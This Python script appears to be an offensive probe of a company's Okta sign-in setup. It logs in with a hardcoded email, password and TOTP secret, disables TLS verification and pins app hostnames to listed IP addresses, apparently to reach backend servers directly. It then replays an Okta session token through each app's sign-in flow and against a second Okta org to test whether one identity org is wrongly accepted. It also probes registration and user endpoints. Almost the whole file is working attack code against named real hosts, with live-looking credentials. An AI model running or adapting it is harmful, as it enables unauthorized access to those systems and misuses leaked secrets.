#!/usr/bin/env python3
# Map which Okta org each microvm-ish app trusts, and whether our identity org is accepted.
import json, time, base64, hmac, hashlib, struct, socket, ssl, urllib.parse
from http.client import HTTPSConnection

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
EMAIL = "alexchen356318@maildrop.cc"; PW = "Nq7-Tv2x-Lp9"
SECRET = "SBBTA7INCV3YYME7"; FID = "uftycjpm4p3n5caMT5d7"
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
ctx.set_alpn_protocols(["http/1.1"])
ipmap = {}
_real = socket.getaddrinfo
socket.getaddrinfo = lambda h, p, *a, **k: _real(ipmap.get(h, h), p, *a, **k)
jar = {}
def ck(host): return "; ".join("%s=%s" % kv for kv in jar.get(host, {}).items())
def take(host, hs):
    for k, v in hs:
        if k.lower() != "set-cookie": continue
        f = v.split(";")[0]
        if "=" not in f: continue
        n, val = f.split("=", 1); low = v.lower()
        if "max-age=0" in low: jar.setdefault(host, {}).pop(n.strip(), None)
        else: jar.setdefault(host, {})[n.strip()] = val.strip()
def http(host, method, path, body=None, ctype=None, extra=None, limit=60000):
    c = HTTPSConnection(host, 443, timeout=25, context=ctx)
    h = {"Host": host, "User-Agent": UA, "Accept": "*/*"}
    ck_ = ck(host)
    if ck_: h["Cookie"] = ck_
    if ctype: h["Content-Type"] = ctype
    if extra: h.update(extra)
    try:
        c.request(method, path, body=body, headers=h)
        r = c.getresponse(); d = r.read(limit); hs = r.getheaders(); c.close(); take(host, hs)
        return r.status, {k.lower(): v for k, v in hs}, d
    except Exception as e:
        try: c.close()
        except Exception: pass
        return None, {"err": "%s:%s" % (type(e).__name__, str(e)[:100])}, b""
def show(t, st, hd, d, n=350):
    print("R %s | %s | loc=%s | err=%s | %s" % (t, st, hd.get("location", "")[:260], hd.get("err", ""),
          d[:n].decode("utf-8", "replace").replace("\n", " ")), flush=True)
def totp(sec, off=0):
    k = base64.b32decode(sec.upper() + "=" * ((8 - len(sec) % 8) % 8))
    d = hmac.new(k, struct.pack(">Q", int(time.time()) // 30 + off), hashlib.sha1).digest()
    o = d[-1] & 0xf
    return "%06d" % ((struct.unpack(">I", d[o:o+4])[0] & 0x7fffffff) % 1000000)

# Okta login on our org
st, hd, d = http("login.circle.com", "POST", "/api/v1/authn",
                 json.dumps({"username": EMAIL, "password": PW}).encode(), "application/json",
                 {"Accept": "application/json"})
j = json.loads(d); ST = j.get("sessionToken")
if not ST and j.get("status") == "MFA_REQUIRED":
    st, hd, d = http("login.circle.com", "POST", "/api/v1/authn/factors/%s/verify" % FID,
                     json.dumps({"stateToken": j["stateToken"], "passCode": totp(SECRET)}).encode(),
                     "application/json", {"Accept": "application/json"})
    ST = json.loads(d).get("sessionToken")
print("ST", bool(ST), (ST or "")[:8], flush=True)

apps = [("microvm.circle.com", ["3.212.0.93"]),
        ("microvm-stg.circle.com", ["44.217.108.0", "18.232.192.50", "18.206.116.244", "44.217.108.202", "44.217.108.110", "54.224.112.200", "3.212.0.93"]),
        ("chatai.circle.com", ["3.212.0.93"]),
        ("chatai-stg.circle.com", ["44.217.108.0", "18.232.192.50", "18.206.116.244", "44.217.108.202", "44.217.108.110", "54.224.112.200"])]
for host, ips in apps:
    for ip in ips:
        ipmap[host] = ip
        st, hd, d = http(host, "GET", "/api/auth/providers")
        if st != 200:
            print("R PROVIDERS %s @%s | %s | %s" % (host, ip, st, d[:80]), flush=True); continue
        print("R PROVIDERS %s @%s | %s | %s" % (host, ip, st, d[:220]), flush=True)
        jar.pop(host, None)
        st, hd, d = http(host, "GET", "/api/auth/csrf")
        try: csrf = json.loads(d)["csrfToken"]
        except Exception:
            show("NO_CSRF", st, hd, d); continue
        body = urllib.parse.urlencode({"csrfToken": csrf, "callbackUrl": "https://%s/" % host, "json": "true"}).encode()
        st, hd, d = http(host, "POST", "/api/auth/signin/okta", body,
                         "application/x-www-form-urlencoded", {"Accept": "application/json"})
        au = hd.get("location", "")
        if not au:
            try: au = json.loads(d).get("url", "")
            except Exception: pass
        p = urllib.parse.urlparse(au); q = urllib.parse.parse_qs(p.query)
        print("SIGNIN %s @%s -> %s%s client=%s redirect=%s" % (host, ip, p.scheme, "://" + (p.netloc or ""), q.get("client_id"), q.get("redirect_uri")), flush=True)
        if not au or not ST: break
        prm = {k: v[0] for k, v in q.items()}; prm["sessionToken"] = ST
        ipmap.setdefault(p.hostname, p.hostname)
        st2, hd2, d2 = http(p.hostname, "GET", p.path + "?" + urllib.parse.urlencode(prm), extra={"Accept": "text/html"})
        loc = hd2.get("location", "")
        print("   AUTHORIZE at %s -> %s loc=%s len=%d" % (p.hostname, st2, loc[:200], len(d2)), flush=True)
        if loc and "error" not in loc:
            cp = urllib.parse.urlparse(loc)
            st3, hd3, d3 = http(host, "GET", cp.path + ("?" + cp.query if cp.query else ""), extra={"Accept": "text/html"})
            print("   CALLBACK %s loc=%s" % (st3, hd3.get("location", "")[:100]), flush=True)
            st4, hd4, d4 = http(host, "GET", "/api/auth/session")
            show("   SESSION", st4, hd4, d4, 400)
            break
        # if 200 login page, also test authorize on other org host
        for alt in ["login.circle.com", "circlefin.okta.com"]:
            if alt == p.hostname: continue
            st5, hd5, d5 = http(alt, "GET", p.path + "?" + urllib.parse.urlencode(prm), extra={"Accept": "text/html"})
            print("   ALT %s -> %s loc=%s len=%d %s" % (alt, st5, hd5.get("location", "")[:150], len(d5), d5[:100]), flush=True)
        break

# circlefin.okta.com login page hints
for path in ["/", "/signin/register", "/api/v1/users/me"]:
    st, hd, d = http("circlefin.okta.com", "GET", path, extra={"Accept": "text/html"})
    print("CFOKTA %s -> %s | %s" % (path, st, d[:300].decode("utf-8", "replace").replace("\n", " ")), flush=True)
print("DONE", flush=True)
